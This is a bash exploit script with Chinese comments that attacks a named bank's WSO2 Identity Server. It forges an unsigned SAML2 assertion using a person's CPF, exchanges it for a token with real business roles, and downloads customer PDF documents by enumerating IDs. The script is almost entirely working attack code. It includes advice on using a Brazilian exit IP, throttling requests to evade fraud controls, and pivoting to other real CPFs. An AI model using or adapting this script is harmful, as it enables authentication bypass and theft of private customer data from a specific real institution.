#!/bin/bash
# WSO2 IS：无签名 SAML2 断言 + 裸 CPF NameID → 真实业务角色 token → 越权下载客户文档
# 与 kb 1761 的关系：1761 是「无签名断言被接受」这一原语；本脚本补上「裸 CPF 命中本地用户存储 → 真实业务角色 → 下游角色门绕过」的完整链与判据。
# 依赖：curl、python3（生成断言 b64 / 解析 JWT）。出口必须在目标国家（本例 region-BR），非本地出口会吃 AkamaiGHost 403。

B=https://wso2identity.sicredi.com.br
CID=DLjfMklspDbAILfyCbgMpnCWPUUa              # 公开 client_id：从门户 SPA 的 environment.json 等静态配置匿名取，不要猜
RURI=https://agro.sicredi.com.br/operacoes/    # 该 client 已注册的 redirect_uri
CPF=<CPF_SUBJECT>                              # 关键：裸 11 位 CPF，不带 @carbon.super 之类 tenant 后缀
APP=https://agro.sicredi.com.br

# ---------- 1) 取 fresh RelayState 与 SP Issuer ----------
curl -sk -c cj.txt -o authz.html \
  "$B/oauth2/authorize?response_type=code&scope=openid&client_id=$CID&redirect_uri=$(python3 -c "import urllib.parse;print(urllib.parse.quote('$RURI',safe=''))")&state=t1"
# 判据：200 且页面含 form action="https://<外部SAML IdP>/affwebservices/public/saml2sso?SPID=..." 与 hidden RelayState
RS=$(grep -o "name='RelayState' value='[^']*'" authz.html | sed "s/.*value='//;s/'$//")
RS2=$(grep -o 'name="RelayState" value="[^"]*"' authz.html | sed 's/.*value="//;s/"$//')
[ -n "$RS" ] || RS="$RS2"
# Issuer 从 HTML 里 SAMLRequest（base64+deflate）解出来，或直接用页面里可见的 SPID 对应值（本例 wso2idt-sp）
ISSUER=wso2idt-sp

# ---------- 2) 构造「无 ds:Signature」的 SAML2 Response，NameID = 裸 CPF ----------
python3 - "$ISSUER" "$CPF" <<'PY' > resp.b64
import sys,base64,datetime
issuer,nameid=sys.argv[1],sys.argv[2]
acs="https://wso2identity.sicredi.com.br/commonauth"
n=datetime.datetime.utcnow()
i1=n.strftime('%Y-%m-%dT%H:%M:%SZ'); i2=(n+datetime.timedelta(minutes=10)).strftime('%Y-%m-%dT%H:%M:%SZ')
x=f'''<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_r1" Version="2.0" IssueInstant="{i1}" Destination="{acs}"><saml:Issuer>{issuer}</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status><saml:Assertion ID="_a1" Version="2.0" IssueInstant="{i1}"><saml:Issuer>{issuer}</saml:Issuer><saml:Subject><saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:unspecified">{nameid}</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="{i2}" Recipient="{acs}"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="{i1}" NotOnOrAfter="{i2}"><saml:AudienceRestriction><saml:Audience>{issuer}</saml:Audience></saml:AudienceRestriction></saml:Conditions><saml:AuthnStatement AuthnInstant="{i1}" SessionIndex="_s1"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></saml:Assertion></samlp:Response>'''
sys.stdout.write(base64.b64encode(x.encode()).decode())
PY

# ---------- 3) 投递到 ACS ----------
# 成功：302 /oauth2/authorize?sessionDataKey=<uuid>
# 失败：302 /authenticationendpoint/retry.do（断言被拒）
curl -sk -b cj.txt -c cj.txt -X POST \
  --data-urlencode "SAMLResponse@resp.b64" --data-urlencode "RelayState=$RS" \
  -D h1.txt -o /dev/null "$B/commonauth"
grep -i '^location:' h1.txt
SDK=$(grep -i '^location:' h1.txt | grep -o 'sessionDataKey=[^&[:space:]]*')

# ---------- 4) 走完授权流程拿 code ----------
curl -sk -b cj.txt -c cj.txt -D h2.txt -o /dev/null "$B/oauth2/authorize?$SDK"
CODE=$(grep -i '^location:' h2.txt | grep -o 'code=[^&[:space:]]*' | cut -d= -f2)

# ---------- 5) 公开 client 兑换 token（无 secret） ----------
curl -sk -X POST \
  --data-urlencode grant_type=authorization_code --data-urlencode "code=$CODE" \
  --data-urlencode "redirect_uri=$RURI" --data-urlencode "client_id=$CID" \
  --data-urlencode scope=openid "$B/oauth2/token" -o tok.json
python3 - <<'PY'
import json,base64
t=json.load(open('tok.json'))['access_token']
p=t.split('.')[1]; p+='='*(-len(p)%4)
print(json.dumps(json.loads(base64.urlsafe_b64decode(p)),ensure_ascii=False,indent=1))
PY
# 关键看 payload：sub == 裸 CPF；role 数组含真实业务角色（本例 protec_tecnico / cintra_tecnico / agro_perito）；
# 以及 Sicredi<业务状态>、name、email；amr 含 SAMLSSOAuthenticator。
# 阴性对照：NameID 写成 <CPF>@carbon.super → 200 但 role 为空；匿名 client_credentials token 同样 0 role。

# ---------- 6) userinfo 复核（证明角色来自服务端而非 token 端伪造） ----------
TOK=$(python3 -c "import json;print(json.load(open('tok.json'))['access_token'])")
curl -sk -H "Authorization: Bearer $TOK" "$B/oauth2/userinfo"; echo

# ---------- 7) 回打下游角色门：越权读客户文档 ----------
# 下游常还要求消费方身份头（本例 identidade / intencao），缺失会 401/403，属网关层而非业务角色层
for ID in 1 2500 5000; do
  curl -sk -o "doc_$ID.bin" -D "doc_$ID.hdr" -w "id=$ID code=%{http_code} size=%{size_download} type=%{content_type}\n" \
    -H "Authorization: Bearer $TOK" -H "identidade: <consumer_id>" -H "intencao: <intent>" \
    "$APP/produtores/backend/v1/documentos/$ID"
done
# 判据矩阵（同一端点，只换 token）：
#   无 Authorization           -> 401（匿名基线）
#   0-role client_credentials  -> 403 {"status":"FORBIDDEN","mensagem":"Acesso negado"}（角色门生效）
#   本次角色 token 不存在 id   -> 404 {"status":"NOT_FOUND","mensagem":"Documento não encontrado."}（已过鉴权进业务层）
#   本次角色 token 存在的 id   -> 200 application/octet-stream + %PDF（真实客户文件）
file doc_2500.bin   # PDF document
# 文本抽取（pypdf）或扫描件 OCR（tesseract）确认内容确为客户资料

# ---------- 8) 横向扩面 ----------
# 换另一个已知真实 CPF 重复 2~7，得到另一组业务角色（本例 agro_perito）；角色不同则下游可见面不同。
# 文档 id 为小整数，可顺序遍历；只读、低频（>=3s/req），避免触发风控。